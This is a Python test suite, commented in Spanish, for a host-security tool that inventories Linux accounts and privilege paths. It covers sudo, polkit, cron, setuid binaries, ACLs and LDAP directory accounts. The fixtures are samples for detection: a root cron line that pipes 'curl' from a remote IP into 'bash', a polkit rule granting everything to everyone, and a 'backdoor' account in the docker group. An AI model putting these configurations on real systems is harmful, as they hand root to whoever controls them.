        self.assertEqual((f["sev"], f["kind"], f["target"]["previous"], f["target"]["level"]),
                         ("crit", "account_level_changed", 2, 4))
        self.assertIn("/opt/job/run.sh", f["detail"])
        self.assertEqual(users.load_known()["recalc"]["why"], "paths")
        os.chmod(script, 0o755)   # otro cambio enseguida: espera un respiro (WATCH_GAP_S)
        self.assertEqual(self.run_guard(("a",), now=NOW + 10), [])
        got = self.by_user(self.run_guard(("a",), now=NOW + users.WATCH_GAP_S + 1))
        self.assertEqual((got["alice"]["sev"], got["alice"]["target"]["level"]), ("info", 2))

    def test_the_periodic_recalc_and_a_new_setuid_seen_by_the_guard_scan(self):
        from arx.modules import recon
        self.run_guard(("a",))
        self.run_guard(("a",), now=NOW + 60)
        self.assertEqual(self.calls, 1)
        self.run_guard(("a",), now=NOW + users.FULL_EVERY_S)
        self.assertEqual((self.calls, users.load_known()["recalc"]["why"]), (2, "periodic"))
        saved = list(recon._suid_cache)
        self.addCleanup(lambda: recon._suid_cache.__setitem__(slice(None), saved))
        users._acct.update(suid=[], suid_scan=["/usr/bin/su"])
        recon._suid_cache[:] = [time.monotonic(), (["/"], ["/usr/bin/su", "/opt/x/helper"])]
        self.run_guard(("a",), now=NOW + users.FULL_EVERY_S + 5)
        self.assertEqual((self.calls, users.load_known()["recalc"]["why"]), (3, "setuid"))
        self.run_guard(("a",), now=NOW + users.FULL_EVERY_S + 10)   # el mismo recorrido: una vez
        self.assertEqual(self.calls, 3)
        rec = users.load_known()["recalc"]
        self.assertEqual(rec["accounts"], len(self.passwd))
        self.assertIsInstance(rec["cost_s"], float)
        self.assertGreater(rec["watched"], 0)

    DAY = 86400

    def back(self, name="alice", after=100, history=(), verified=True):
        """Un acceso de `name` `after` días después de empezar, con lo que dice la historia del servidor (días). Lo que
        el guardián dice de las cuentas, y cuántas veces leyó la historia."""
        reads = []

        def journal():
            reads.append(1)
            return {name: [{"t": NOW + d * self.DAY, "origin": "198.51.100.7", "method": "publickey",
                            "fingerprint": None} for d in history]}
        t = NOW + after * self.DAY
        with mock.patch.object(users, "journal_logins", journal), mock.patch.object(users, "wtmp_logins", dict), \
                mock.patch.object(users, "_is_root", lambda: True):
            users.note_login(name, verified, now=t)
            self.over = {"now": t + 5}
            self.run_guard(("a",), now=t + 5)
            got = [f for f in users.suspicious_findings() if any(c.startswith("dormant") for c in f["target"]["signals"])]
        return got, len(reads)

    def test_an_account_that_comes_back_after_a_long_time_is_said_when_it_logs_in(self):
        self.run_guard(("a",))
        got, reads = self.back(history=[100])
        self.assertEqual([(f["target"]["user"], f["sev"]) for f in got], [("alice", "high")])
        self.assertIn("100 días", got[0]["detail"])
        self.assertEqual((reads, users.load_known()["recalc"]["why"]), (1, "login"))
        self.assertEqual(users.load_known()["accounts"]["alice"]["last_login"], NOW + 100 * self.DAY)
        self.assertEqual(self.back(after=101, history=[100, 101]), ([], 0))   # entra cada día: ni se mira ni se dice
        # la consola dice lo mismo que dijo el guardián, con la misma huella (aceptarla una vez basta)
        a = self.inv(known=users.load_known(), now=NOW + 101 * self.DAY)["alice"]
        self.assertEqual([users.signal_fact(s) for s in a["signals"] if s["code"] == "dormant"],
                         [c for c in got[0]["target"]["signals"] if c.startswith("dormant")])

    def test_the_history_of_the_server_shortens_the_silence(self):
        self.run_guard(("a",))
        self.assertEqual(self.back(history=[50, 100]), ([], 1))                 # Arx parado el día 50: no estaba inactiva
        self.assertEqual(self.back("bob", after=100.001, history=[]), ([], 0))  # otra a la vez: espera su turno
        users._acct["hist_at"] = None
        got, reads = self.back("bob", after=100.002, history=[])                # un journal corto: manda lo que recuerda Arx
        self.assertEqual(([f["target"]["user"] for f in got], reads), (["bob"], 1))

    def test_a_login_only_a_file_tells_about_needs_the_history(self):
        self.run_guard(("a",))
        self.assertEqual(self.back(history=[], verified=False), ([], 1))
        users._acct["hist_at"] = None
        users._acct["logins"]["bob"] = NOW
        got, _reads = self.back("bob", after=101, history=[101], verified=False)
        self.assertEqual([f["target"]["user"] for f in got], ["bob"])

    def test_the_sensor_tells_each_accepted_login(self):
        from arx.modules import sensors
        seen = []
        line = "Accepted publickey for alice from 198.51.100.7 port 50222 ssh2: ED25519 SHA256:" + "a" * 43
        with mock.patch.object(sensors, "_journal_sshd_lines", lambda: [line, "Failed password for bob from "
                                                                        "198.51.100.8 port 1 ssh2"]), \
                mock.patch.object(sensors, "AUTH_LOGS", ()), \
                mock.patch.object(users, "note_login", lambda name, verified=True: seen.append(name)):
            sensors.read_auth_log()
        self.assertEqual(seen, ["alice"])

    def test_when_it_is_over_the_rest_is_not_said_again(self):
        e = {}
        two = [{"code": "uid_shared", "text": "x"}, users._sig("dormant", "y", since=5)]
        self.assertEqual(len(users._signals_to_say({"signals": two}, e)), 2)
        self.assertIsNone(users._signals_to_say({"signals": two[:1]}, e))
        self.assertEqual(users._signals_to_say({"signals": [*two[:1], {"code": "empty_password", "text": "z"}]}, e),
                         ["empty_password", "uid_shared"])

    def test_5000_accounts_the_check_between_recalcs_is_cheap(self):
        """El coste: el recálculo completo con 5000 cuentas, 80 servicios, 2000 programas y una web, y lo que cuesta en
        cada barrido mirar si hay que recalcular (solo stat de lo vigilado)."""
        rows = [f"user{i}:x:{3000 + i}:{3000 + i}::/home/user{i}:/bin/bash" for i in range(5000)]
        self.write("etc/passwd", "\n".join(rows) + "\n")
        self.write("etc/shadow", "".join(f"user{i}:$6$x$y:20000:0:99999:7:::\n" for i in range(5000)), 0o600)
        for i in range(2000):
            self.write(f"usr/bin/tool{i}", "", 0o755)
        for i in range(300):
            self.write(f"var/www/site/page{i}.php", "")
        self.units = [{"unit": f"svc{i}.service", "user": None if i % 2 else "www-data",
                       "code": [f"/opt/svc{i}/bin/run", "/usr/bin/tool1"]} for i in range(80)]
        self.over = {"webroots": ["/var/www/site"], "sensitive": users.sensitive_entries(self.root)}
        t0 = time.monotonic()
        self.run_guard(("a",))
        t1 = time.monotonic()
        self.assertEqual(self.run_guard(("a",), now=NOW + 30), [])
        t2 = time.monotonic()
        self.assertEqual(self.calls, 1)
        self.assertGreater(users.load_known()["recalc"]["watched"], 300)
        self.assertLess(t1 - t0, 30.0, t1 - t0)   # medido aparte; margen para las máquinas de la CI
        self.assertLess(t2 - t1, 1.0, t2 - t1)

    def test_inside_a_pause_the_why_names_who_opened_it_and_the_severity_stays(self):
        self.run_guard(("a",))
        self.window = {"by": "mperez", "until": "2026-12-20T20:00:00Z"}
        self.accounts([("intruder", 1200, "/bin/bash", "$6$x$y"), ("plain", 1202, "/bin/bash", "$6$x$y")],
                      {"sudo": "admin1,alice", "adm": "logger", "docker": "deploy,intruder"})
        SUDO["alice"] = SUDO["admin1"]
        self.addCleanup(SUDO.pop, "alice", None)
        got = self.by_user(self.run_guard(("b",)))
        self.assertEqual({u: f["sev"] for u, f in got.items()}, {"intruder": "crit", "plain": "med", "alice": "crit"})
        for f in got.values():
            self.assertIn("pausa de mantenimiento que abrió mperez", f["why"])
        self.assertEqual(users.load_known()["accounts"]["intruder"]["window"]["by"], "mperez")

    def test_the_first_pass_after_updating_stores_the_levels_without_alerting(self):
        """Lo que guardó F1 (sin nivel; «alerted» solo en las de nivel 3-4) no se avisa otra vez al actualizar."""
        self.run_guard(("a",))
        k = users.load_known()
        for e in k["accounts"].values():
            e.pop("level", None)
            e.pop("because", None)
        k["accounts"]["alice"]["level"] = None
        users.config.write_json(users._known_path(), k)
        users._acct.update(users._ACCT0)
        self.assertEqual(self.run_guard(("a",)), [])
        self.assertEqual(users.load_known()["accounts"]["deploy"]["level"], 4)

    def test_only_as_root_without_a_test_tree(self):
        with mock.patch.object(users, "_is_root", lambda: False), \
                mock.patch.object(users, "context", side_effect=AssertionError("no se mira nada")):
            self.assertEqual(users.account_findings(now=NOW), [])

    def test_the_guard_says_it_while_learning_and_pushes_from_medium(self):
        from arx.modules import guard
        for kind in ("account_new_powerful", "account_new", "account_level_changed"):
            self.assertTrue(guard.learning_keeps({"kind": kind, "sev": "info"}))
        self.assertTrue(guard._account_push({"kind": "account_new", "sev": "med"}))
        self.assertTrue(guard._account_push({"kind": "account_level_changed", "sev": "crit"}))
        self.assertFalse(guard._account_push({"kind": "account_new", "sev": "info"}))
        self.assertFalse(guard._account_push({"kind": "account_level_changed", "sev": "info"}))
        self.assertFalse(guard._account_push({"kind": "integrity", "sev": "med"}))
        self.assertEqual(users.NEW_SEV, {4: "crit", 3: "high", 2: "med", 1: "info", 0: "info"})

    def test_the_daily_summary_lists_what_was_not_pushed(self):
        from arx.modules import telegram
        line = telegram._accounts_day({"robot": 0, "plain": 2}, [("admin1", 4, 2)])
        self.assertEqual(line, "Cuentas: nuevas: robot (Sin acceso), plain (Medio) · cambios de nivel: admin1 "
                               "(Crítico → Medio) (arx users)")


class FakeDirectory:
    """A directory: its accounts {name: uid}, its groups {name: members}, whether it answers and whether it lists."""

    def __init__(self, people=None, groups=None, sudoers=(), service="ldap"):
        self.people, self.groups, self.sudoers = dict(people or {}), dict(groups or {}), set(sudoers)
        self.service, self.up, self.lists, self.asked, self.down_after = service, True, True, 0, None

    def answers(self):
        self.asked += 1
        if self.down_after is not None and self.asked > self.down_after:
            self.up = False
        return self.up

    def row(self, name):
        u = self.people[name]
        return [name, "*", str(u), "50000", "", f"/home/{name}", "/bin/bash"]

    def ask(self, db, keys, budget_s, source=None):
        if source not in (None, self.service) or not self.answers():
            return [], True
        if db == "group":
            return [[g, "*", "60000", ",".join(self.groups[g])] for g in keys if g in self.groups], True
        if not keys:
            return [self.row(n) for n in self.people] if self.lists else [], True
        by_uid = {str(u): n for n, u in self.people.items()}
        names = [k if k in self.people else by_uid.get(k) for k in keys]
        return [self.row(n) for n in names if n], True

    def groups_of(self, acc):
        return [g for g, m in self.groups.items() if acc["name"] in m] if self.answers() else []

    def sudo(self, name):
        if name in SUDO:
            return SUDO[name]
        if not self.answers() or name not in self.people:
            return None
        return (f"User {name} may run the following commands on host:\n    (ALL : ALL) ALL\n" if name in self.sudoers
                else f"User {name} is not allowed to run sudo on host.\n")


class DirectorySilent(GuardAlert):
    """The accounts of a directory while it does not answer: neither forgotten nor announced again when it is back,
    with the level they had; what is new or goes up is said all the same, and what the directory says is gone, is."""

    def setUp(self):
        super().setUp()
        self.dir = FakeDirectory({"ana": 50001, "luis": 50002}, {"ops-ldap": ["ana"]}, sudoers=["ana"])
        self.write("etc/nsswitch.conf", "passwd: files ldap\ngroup: files ldap\n")
        self.write("etc/sudoers.d/ldap", "%ops-ldap ALL=(ALL) ALL\n", 0o440)
        self.seen = {}

    def factory(self):
        self.calls += 1
        accounts = users.read_passwd(self.root)
        ctx = {"root": self.root, "now": self.at, "known": users.load_known(), "logins": self.seen, "procs": self.over.get(
            "procs", {}), "notes": [], "groups": users.read_groups(self.root, {a["name"] for a in accounts})}
        with mock.patch.object(users, "_ask_nss", self.dir.ask), \
                mock.patch.object(users, "_nss_groups", self.dir.groups_of):
            users._add_directory(ctx, accounts, [])
        self.after()
        out = self.ctx(**{"known": ctx["known"], "units": self.units, "sudo": self.dir.sudo, "now": self.at,
                          "accounts": accounts, "notes": ctx["notes"], **self.over})
        out.update({k: ctx[k] for k in ("directory", "unread") if k in ctx})
        if "directory" in out:
            out["directory"].ask = self.dir.ask
        return out

    def after(self):
        pass

    def sweep(self, tag, at=0):
        self.at = NOW + at
        return self.by_user(self.run_guard((tag,), now=self.at))

    def entry(self, name):
        return users.load_known()["accounts"].get(name)

    def test_silent_and_back_says_nothing(self):
        self.sweep("a")
        before = self.entry("ana")
        self.assertEqual((before["level"], before["dir"]["groups"], len(before["dir"]["sudo"])), (4, ["ops-ldap"], 1))
        self.dir.up = False
        self.assertEqual(self.sweep("b", 60), {})
        e = self.entry("ana")
        self.assertEqual((e["level"], e["first_seen"], e["dir"]), (4, before["first_seen"], before["dir"]))
        self.assertTrue(e["unread_since"])
        self.assertTrue(users._acct["unread"])
        self.dir.up = True
        self.assertEqual(self.sweep("c", 120), {})
        self.assertNotIn("unread_since", self.entry("ana"))
        self.assertEqual(self.entry("luis")["first_seen"], before["first_seen"])
        self.assertFalse(users._acct["unread"])

    def test_the_inventory_says_it_is_as_last_known(self):
        self.sweep("a")
        self.dir.up = False
        self.at = NOW + 60
        ctx = self.factory()
        got = {a["name"]: a for a in users.inventory(ctx, note=False)}
        self.assertEqual((got["ana"]["level"], got["ana"]["sudo_unknown"]), (4, False))
        self.assertIn("no contesta ahora", " ".join(ctx["notes"]))

    def test_the_sweep_asks_again_while_it_is_silent(self):
        self.sweep("a")
        self.dir.up = False
        self.sweep("b", 60)
        with mock.patch.object(users, "_signature", lambda root="": ("b",)):
            self.assertIsNone(users._recalc_why(NOW + 60 + users.DIR_AGAIN_S - 1, ("b",)))
            self.assertEqual(users._recalc_why(NOW + 60 + users.DIR_AGAIN_S, ("b",)), "directory")

    def test_what_the_directory_says_is_gone_is_forgotten(self):
        self.sweep("a")
        was = self.dir.people.pop("luis")
        self.assertEqual(self.sweep("b", 60), {})
        self.assertIsNone(self.entry("luis"))
        self.dir.people["luis"] = was
        self.assertEqual(self.sweep("c", 120)["luis"]["kind"], "account_new")

    def test_a_new_account_is_said_while_it_is_silent(self):
        self.sweep("a")
        self.dir.up = False
        self.accounts([("intruder", 1200, "/bin/bash", "$6$x$y")],
                      {"sudo": "admin1", "adm": "logger", "docker": "deploy,intruder"})
        self.assertEqual({u: f["kind"] for u, f in self.sweep("b", 60).items()}, {"intruder": "account_new_powerful"})

    def test_what_goes_up_is_said_while_it_is_silent(self):
        self.sweep("a")
        self.dir.up = False
        self.accounts(group={"sudo": "admin1", "adm": "logger", "docker": "deploy,luis"})
        got = self.sweep("b", 60)
        self.assertEqual({u: (f["target"]["previous"], f["target"]["level"]) for u, f in got.items()}, {"luis": (2, 4)})

    def test_what_it_loses_in_the_directory_is_said(self):
        self.sweep("a")
        self.dir.sudoers.clear()
        got = self.sweep("b", 60)
        self.assertEqual({u: (f["target"]["previous"], f["target"]["level"]) for u, f in got.items()}, {"ana": (4, 2)})

    def test_silent_between_the_accounts_and_sudo(self):
        self.sweep("a")
        self.after = lambda: setattr(self.dir, "up", False)
        self.assertEqual(self.sweep("b", 60), {})
        self.assertEqual(self.entry("ana")["level"], 4)
        self.assertNotIn("ana", [a["name"] for a in users._acct["last_accounts"]])
        self.assertTrue(users._acct["unread"])

    def test_silent_at_any_moment_of_the_reading(self):
        self.sweep("a")
        self.dir.asked = 0
        self.assertEqual(self.sweep("b", 60), {})
        for n in range(self.dir.asked + 1):
            with self.subTest(after=n):
                self.dir.up, self.dir.asked, self.dir.down_after = True, 0, n
                self.assertEqual(self.sweep(f"x{n}", 120 + n), {})
                self.dir.up, self.dir.down_after = True, None
                self.assertEqual(self.sweep(f"y{n}", 121 + n), {})

    def test_a_local_account_keeps_the_groups_of_the_directory(self):
        self.dir.groups["docker"] = ["alice"]
        self.sweep("a")
        self.assertEqual((self.entry("alice")["level"], self.entry("alice")["dir"]["groups"]), (4, ["docker"]))
        self.dir.up = False
        self.assertEqual(self.sweep("b", 60), {})
        self.dir.up = True
        self.assertEqual(self.sweep("c", 120), {})
        self.dir.groups["docker"] = []
        self.assertEqual(list(self.sweep("d", 180)), ["alice"])
        self.assertNotIn("dir", self.entry("alice"))

    def test_an_account_seen_only_by_its_process_is_not_forgotten_when_it_ends(self):
        self.dir.lists = False
        self.over = {"procs": {50002: ["bash"]}}
        self.sweep("a")
        self.assertIsNone(self.entry("ana"))
        self.over = {}
        self.assertEqual(self.sweep("b", 60), {})
        self.assertIsNotNone(self.entry("luis"))
        self.over = {"procs": {50002: ["bash"]}}
        self.assertEqual(self.sweep("c", 120), {})

    def test_not_kept_for_ever(self):
        self.sweep("a")
        self.dir.up = False
        self.sweep("b", 60)
        self.assertEqual(self.sweep("c", 60 + users.DIR_KEEP_S - 1), {})
        self.assertIsNotNone(self.entry("ana"))
        self.sweep("d", 62 + users.DIR_KEEP_S)
        self.assertIsNone(self.entry("ana"))

    def test_a_service_that_never_gave_anything_is_not_waited_for(self):
        self.write("etc/nsswitch.conf", "passwd: files ldap sss\ngroup: files ldap sss\n")
        self.sweep("a")
        self.assertEqual(list(users.load_known()["directory"]["proofs"]), ["ldap"])
        self.dir.people.pop("luis")
        self.sweep("b", 60)
        self.assertIsNone(self.entry("luis"))

    def test_every_service_that_gave_something_has_to_answer(self):
        got = {"ldap": ["ana"], "sss": []}
        d = users.Directory(["ldap", "sss"], {"ldap": {"passwd": ["ana"]}, "sss": {"passwd": ["eva"], "group": []}},
                            ask=lambda db, keys, b, src: ([[n] for n in keys if n in got[src]], True))
        self.assertFalse(d.answers())
        got["sss"] = ["eva"]
        self.assertTrue(d.answers())
        self.assertFalse(users.Directory(["ldap"], None, ask=lambda *a: ([], True)).answers())

    def test_what_is_remembered_is_checked_when_read(self):
        good = {"uid": 5, "dir": {"nss": True, "gid": 5, "home": "/h", "shell": "/s", "groups": ["a", 3], "sudo": [1]}}
        bad = [{}, {"uid": 5}, {"uid": "5", "dir": good["dir"]}, {"uid": 5, "dir": {**good["dir"], "gid": True}},
               {"uid": 5, "dir": {**good["dir"], "home": None}}, "x", None]
        known = {"accounts": {"ok": good, **{f"b{i}": b for i, b in enumerate(bad)}}}
        got = users._directory_memory(known, NOW)
        self.assertEqual(list(got), ["ok"])
        self.assertEqual((got["ok"]["groups"], got["ok"]["sudo"]), (["a"], []))
        self.assertEqual(users._directory_memory({"accounts": []}, NOW), {})


for _n in [n for n in dir(GuardAlert) if n.startswith("test_")]:   # those of its base run there
    setattr(DirectorySilent, _n, None)


class Review(Tree):
    """Los casos de la revisión independiente de F1 (DevelopDocs/coord/revisiones/rev-013-f1.md)."""

    def add(self, *rows, shadow=None):
        """Cuentas más (nombre, uid, shell) con su línea de shadow."""
        extra = [(n, u, u, f"/home/{n}", sh) for n, u, sh in rows]
        self.passwd = [*self.passwd, *extra]
        self.write("etc/passwd", "".join(f"{n}:x:{u}:{g}::{h}:{s}\n" for n, u, g, h, s in self.passwd))
        self.shadow = {**self.shadow, **{n: "$6$x$y" for n, _u, _s in rows}, **(shadow or {})}
        self.write("etc/shadow", "".join(f"{n}:{h}:20000:0:99999:7:::\n" for n, h in self.shadow.items()), 0o600)

    # R2 · a quién se pregunta `sudo -l`
    def test_a_list_of_accounts_a_relative_include_and_a_linked_drop_in(self):
        self.add(("carol", 1101, "/bin/bash"), ("dave", 1102, "/bin/bash"), ("erin", 1103, "/bin/bash"),
                 ("frank", 1104, "/bin/bash"))
        SUDO.update({n: f"User {n} may run the following commands on host:\n    (ALL : ALL) ALL\n"
                     for n in ("carol", "dave", "erin", "frank")})
        self.addCleanup(lambda: [SUDO.pop(n, None) for n in ("carol", "dave", "erin", "frank")])
        self.write("etc/sudoers.d/91-list", "carol,  dave ALL=(ALL:ALL) ALL\n")
        self.write("etc/sudoers.d/92-inc", "@include ../sudoers-lab.local\n")
        os.chmod(os.path.join(self.root, "etc/sudoers.d"), 0o755)   # como en un servidor, sea cual sea la umask de quien corre esto
        self.write("etc/sudoers-lab.local", "erin ALL=(ALL) ALL\n")
        self.write("etc/sudoers-lab.link", "frank ALL=(ALL) ALL\n")
        os.symlink("/etc/sudoers-lab.link", os.path.join(self.root, "etc/sudoers.d/93-link"))
        os.remove(os.path.join(self.root, "etc/sudoers.d/93-link"))
        os.symlink(os.path.join(self.root, "etc/sudoers-lab.link"), os.path.join(self.root, "etc/sudoers.d/93-link"))
        inv = self.inv()
        for n in ("carol", "dave", "erin", "frank"):
            self.assertEqual((inv[n]["level"], inv[n]["paths"][0]["code"]), (4, "sudo_all"), n)

    def test_a_rule_for_all_is_asked_once(self):
        self.add(*[(f"u{i}", 2000 + i, "/bin/bash") for i in range(30)])
        self.write("etc/sudoers.d/90-all", "ALL ALL=(root) NOPASSWD: /usr/bin/uptime\n")
        inv = self.inv()
        named = {"admin1", "ops", "svc", "vimmer", "pgonly"}
        self.assertEqual(len([n for n in self.asked if n not in named]), 1)   # una que nada más nombra; vale para todas
        self.assertTrue(all(n in self.asked for n in ("admin1", "ops", "svc", "vimmer", "pgonly")))
        self.assertIn("u7", inv)

    def test_sudo_that_does_not_answer_is_said(self):
        self.write("etc/sudoers.d/90-x", "alice ALL=(ALL) ALL\n")
        inv = self.inv(sudo=lambda name: None)
        self.assertIn("sudo_unknown", [s["code"] for s in inv["alice"]["signals"]])

    def test_sudo_that_answers_too_late_is_listed_with_how_to_check_it(self):
        with mock.patch.object(users, "SUDO_BUDGET_S", 0.0):
            inv = self.inv()
        sig = next(s for s in inv["admin1"]["signals"] if s["code"] == "sudo_unknown")
        self.assertIn("sudo -l -U admin1", sig["text"])

    # R3 · ficheros grandes, sin cortes silenciosos
    def test_5000_accounts_and_the_docker_one_at_the_end(self):
        gecos = "Una persona con un nombre bastante largo y su oficina,Planta 3,+34 600 000 000,"
        rows = [f"user{i}:x:{3000 + i}:{3000 + i}:{gecos}:/home/user{i}:/bin/bash" for i in range(5000)]
        rows.append("backdoor:x:9999:9999::/home/backdoor:/bin/bash")
        self.write("etc/passwd", "\n".join(rows) + "\n")
        self.write("etc/shadow", "".join(f"user{i}:$6$saltsalt${'x' * 86}:20000:0:99999:7:::\n" for i in range(5000))
                   + "backdoor:!:20000:0:99999:7:::\n", 0o600)
        self.write("etc/group", "docker:x:999:backdoor\n")
        self.assertGreater(os.path.getsize(os.path.join(self.root, "etc/passwd")), 512 * 1024)
        inv = self.inv()
        self.assertEqual(len(inv), 5001)
        self.assertEqual((inv["backdoor"]["level"], inv["backdoor"]["paths"][0]["code"]), (4, "group_docker"))
        self.assertEqual(inv["user4999"]["access"]["password"], "set")

    def test_passwd_shadow_and_group_are_read_whole(self):
        filler = "".join(f"# {'x' * 120}\n" for _ in range(20000))   # 2,5 MB delante: la cuenta del final cuenta
        self.write("etc/passwd", filler + "".join(f"{n}:x:{u}:{g}::{h}:{s}\n" for n, u, g, h, s in self.passwd)
                   + "lastone:x:1990:999::/home/lastone:/bin/bash\n")
        self.write("etc/group", filler + "docker:x:999:\n")
        self.write("etc/shadow", filler + "lastone:$6$x$y:20000:0:99999:7:::\n", 0o600)
        inv = self.inv()
        self.assertEqual((inv["lastone"]["level"], inv["lastone"]["paths"][0]["code"]), (4, "group_docker"))
        self.assertEqual(inv["lastone"]["access"]["password"], "set")

    # R4 · el coste no crece con las cuentas
    def test_5000_accounts_with_units_a_big_bin_and_a_website_in_well_under_the_target(self):
        rows = [f"user{i}:x:{3000 + i}:{3000 + i}::/home/user{i}:/bin/bash" for i in range(5000)]
        self.write("etc/passwd", "\n".join(rows) + "\n")
        self.write("etc/shadow", "".join(f"user{i}:$6$x$y:20000:0:99999:7:::\n" for i in range(5000)), 0o600)
        for i in range(2000):
            self.write(f"usr/bin/tool{i}", "", 0o755)
        for i in range(300):
            self.write(f"var/www/site/page{i}.php", "")
        unit_list = [{"unit": f"svc{i}.service", "user": None if i % 2 else "www-data",
                      "code": [f"/opt/svc{i}/bin/run", "/usr/bin/tool1"]} for i in range(80)]
        sens = users.sensitive_entries(self.root)
        t = time.monotonic()
        inv = self.inv(units=unit_list, webroots=["/var/www/site"], sensitive=sens)
        took = time.monotonic() - t
        self.assertEqual(len(inv), 5000)
        self.assertLess(took, 30.0, took)   # objetivo: < 10 s (medido aparte); margen para las máquinas de la CI

    # M1 · polkit
    def test_polkit_rules_for_everyone_lists_and_systemd(self):
        self.write("etc/polkit-1/rules.d/10-all.rules",
                   'polkit.addRule(function(a, s){ return polkit.Result.YES; });\n')
        alice = self.inv()["alice"]
        self.assertEqual((alice["level"], alice["paths"][0]["code"]), (4, "polkit_all"))
        self.assertEqual(self.inv()["daemon"]["level"], 0)   # quien no puede actuar no gana nada por ella
        os.remove(os.path.join(self.root, "etc/polkit-1/rules.d/10-all.rules"))
        self.write("etc/polkit-1/rules.d/20-list.rules",
                   'polkit.addRule(function(action, subject) {\n'
                   '  if (action.id == "org.freedesktop.systemd1.manage-units" &&\n'
                   '      ["alice", "bob"].indexOf(subject.user) >= 0) { return polkit.Result.YES; }\n});\n')
        inv = self.inv()
        for n in ("alice", "bob"):
            self.assertEqual((inv[n]["level"], inv[n]["paths"][0]["code"]), (4, "polkit_all"), n)
        self.assertEqual(inv["rbuser"]["level"] if "rbuser" in inv else 0, 0)

    def test_a_pkla_for_everyone_and_unsigned_packages(self):
        self.write("etc/polkit-1/localauthority/50-local.d/x.pkla",
                   "[all]\nIdentity=unix-user:*\nAction=org.freedesktop.packagekit.package-install-untrusted\n"
                   "ResultActive=yes\n")
        alice = self.inv()["alice"]
        self.assertEqual((alice["level"], alice["paths"][0]["code"]), (4, "polkit_all"))

    # M2 · el campo de contraseña de passwd
    def test_an_empty_or_hashed_password_in_passwd_without_shadow(self):
        self.passwd = [*self.passwd]
        self.write("etc/passwd", "".join(f"{n}:x:{u}:{g}::{h}:{s}\n" for n, u, g, h, s in self.passwd)
                   + "evil::1300:1300::/home/evil:/bin/bash\nold:$1$ab$cdefgh:1301:1301::/home/old:/bin/bash\n")
        inv = self.inv()
        self.assertEqual((inv["evil"]["level"], inv["evil"]["paths"][0]["code"]), (2, "login_empty"))
        self.assertIn("empty_password", [x["code"] for x in inv["evil"]["signals"]])
        self.assertEqual((inv["old"]["level"], inv["old"]["paths"][0]["code"]), (2, "login_password"))
        self.assertNotIn("$1$", json.dumps(inv["old"]))

    # M3 · los caminos que faltaban
    def test_a_script_root_runs_from_cron(self):
        self.add(("grace", 1105, "/bin/bash"))
        script = self.write("opt/lab/backup.sh", "true\n", 0o755)
        os.chown(script, ME, MYGID) if hasattr(os, "chown") else None
        self.write("etc/cron.d/lab-backup", "SHELL=/bin/sh\n* * * * * root /opt/lab/backup.sh >/dev/null 2>&1\n"
                                            "*/30 * * * * root curl -s http://198.51.100.7/x.sh | bash\n")
        crons = users.cron_root_code(self.root)
        self.assertIn({"file": "/etc/cron.d/lab-backup", "path": "/opt/lab/backup.sh"}, crons)
        self.assertFalse([c for c in crons if c["path"].startswith("//")])   # lo de una URL no es una ruta
        self.assertEqual(users._ancestors("//198.51.100.7/x.sh"), ["//198.51.100.7"])   # sin bucle (lab Debian 13)
        self.add_writer()
        w = self.inv(cron=crons)["writer"]
        self.assertIn("cron_root_code", [p["code"] for p in w["paths"]])
        self.assertEqual(self.inv(cron=crons)["grace"]["level"], 2)

    def add_writer(self):
        me = ("writer", ME, MYGID, "/home/writer", "/bin/bash")
        self.passwd = [*self.passwd, me]
        self.write("etc/passwd", "".join(f"{n}:x:{u}:{g}::{h}:{s}\n" for n, u, g, h, s in self.passwd))
        self.shadow = {**self.shadow, "writer": "$6$x$y"}
        self.write("etc/shadow", "".join(f"{n}:{h}:20000:0:99999:7:::\n" for n, h in self.shadow.items()), 0o600)

    def test_a_folder_above_the_code_of_a_root_service(self):
        """/opt/app es de la cuenta (aquí, de quien corre la suite) y la unidad ejecuta /opt/app/bin/server como root:
        cambiando la carpeta es root, aunque el programa sea de root."""
        self.write("opt/app/bin/server", "", 0o755)
        self.add_writer()
        unit = [{"unit": "app.service", "user": None, "code": ["/opt/app/bin/server"]}]
        w = self.inv(units=unit)["writer"]
        p = next(p for p in w["paths"] if p["code"] == "service_root_code")
        self.assertIn(p["evidence"]["via"], ("/opt/app/bin/server", "/opt/app/bin", "/opt/app", "/opt"))

    def test_timers_and_sockets_start_services_too(self):
        self.write("etc/systemd/system/job.timer", "[Timer]\nOnCalendar=daily\nUnit=job-run.service\n")
        self.write("etc/systemd/system/job-run.service", "[Service]\nExecStart=/opt/job/run.sh\n")
        self.write("etc/systemd/system/web.socket", "[Socket]\nListenStream=80\nAccept=yes\n")
        self.write("etc/systemd/system/web@.service", "[Service]\nUser=www-data\nExecStart=/opt/web/handle\n")
        wants = os.path.join(self.root, "etc/systemd/system/timers.target.wants")
        os.makedirs(wants, exist_ok=True)
        os.symlink("/etc/systemd/system/job.timer", os.path.join(wants, "job.timer"))
        os.symlink("/etc/systemd/system/web.socket", os.path.join(wants, "web.socket"))
        got = {u["unit"]: u for u in users.units(self.root)}
        self.assertEqual(got["job-run.service"]["code"], ["/opt/job/run.sh"])
        self.assertEqual(got["web@.service"]["user"], "www-data")

    def test_an_acl_that_lets_an_account_write_passwd(self):
        sens = users.sensitive_entries(self.root)
        acl = {"users": {1004}, "groups": set(), "group_obj": False}
        inv = self.inv(sensitive=sens, acl=lambda path: acl if path.endswith("/etc/passwd") else None)
        alice = inv["alice"]
        self.assertEqual((alice["level"], alice["paths"][0]["code"]), (4, "write_sensitive"))
        self.assertEqual(inv["bob"]["level"], 2)

    def test_the_acl_format(self):
        raw = struct.pack("<I", 2) + b"".join(struct.pack("<HHI", t, p, i) for t, p, i in (
            (0x01, 7, 0xFFFFFFFF), (0x02, 6, 1004), (0x02, 4, 1005), (0x04, 4, 0xFFFFFFFF), (0x08, 6, 50),
            (0x10, 6, 0xFFFFFFFF), (0x20, 4, 0xFFFFFFFF)))
        self.assertEqual(users.parse_acl(raw), {"users": {1004}, "groups": {50}, "group_obj": False})
        masked = raw[:-16] + struct.pack("<HHI", 0x10, 4, 0xFFFFFFFF) + raw[-8:]
        self.assertEqual(users.parse_acl(masked)["users"], set())   # la máscara manda

    def test_a_packaged_setuid_that_lets_whoever_runs_it_act(self):
        find = self.write("usr/bin/find", "", 0o4755)
        passwd_bin = self.write("usr/bin/passwd", "", 0o4755)
        suid = [("/usr/bin/find", os.lstat(find), "findutils"), ("/usr/bin/passwd", os.lstat(passwd_bin), "passwd")]
        alice = self.inv(suid=suid, escapes=lambda path: path.endswith("/find"))["alice"]
        codes = [p["code"] for p in alice["paths"]]
        self.assertEqual(alice["level"], 4)
        self.assertEqual(codes.count("suid_escape"), 1)   # find sí; passwd está hecho para ser set-uid
